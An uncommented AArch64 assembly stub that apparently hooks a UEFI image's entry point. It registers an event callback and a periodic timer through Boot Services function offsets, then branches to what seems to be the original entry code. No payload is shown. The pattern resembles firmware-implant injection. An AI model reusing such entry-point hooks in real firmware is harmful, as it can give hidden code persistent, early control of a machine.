.text
.global _start
_start:
start_lbl:
adr x20, start_lbl
movz x12, #53248
movk x12, #1, lsl #16
sub x20, x20, x12
sub sp, sp, #0x100
str x19, [sp, #0x40]
str x21, [sp, #0x48]
str x22, [sp, #0x50]
str x30, [sp, #0x58]
movz x12, #59392
movk x12, #1, lsl #16
add x21, x20, x12
movz x12, #43232
movk x12, #1, lsl #16
add x12, x20, x12
ldr x22, [x12]
mov w0, #0x200
mov x1, #8
movz x2, #54784
movk x2, #1, lsl #16
add x2, x20, x2
mov x3, xzr
movz x4, #59920
movk x4, #1, lsl #16
add x4, x20, x4
movz x5, #59944
movk x5, #1, lsl #16
add x5, x20, x5
ldr x16, [x22, #0x170]
blr x16
str x0, [x21, #0x1a8]
movz w0, #512
movk w0, #32768, lsl #16
mov x1, #8
movz x2, #54784
movk x2, #1, lsl #16
add x2, x20, x2
mov x3, xzr
movz x4, #59952
movk x4, #1, lsl #16
add x4, x20, x4
ldr x16, [x22, #0x50]
blr x16
str x0, [x21, #0x1b0]
movz x12, #59952
movk x12, #1, lsl #16
add x12, x20, x12
ldr x0, [x12]
mov x1, #2
movz x2, #11520
movk x2, #305, lsl #16
ldr x16, [x22, #0x58]
blr x16
str x0, [x21, #0x1b8]
movz x12, #11452
add x12, x20, x12
ldr x19, [sp, #0x40]
ldr x21, [sp, #0x48]
ldr x22, [sp, #0x50]
ldr x30, [sp, #0x58]
add sp, sp, #0x100
mov x0, xzr
br x12
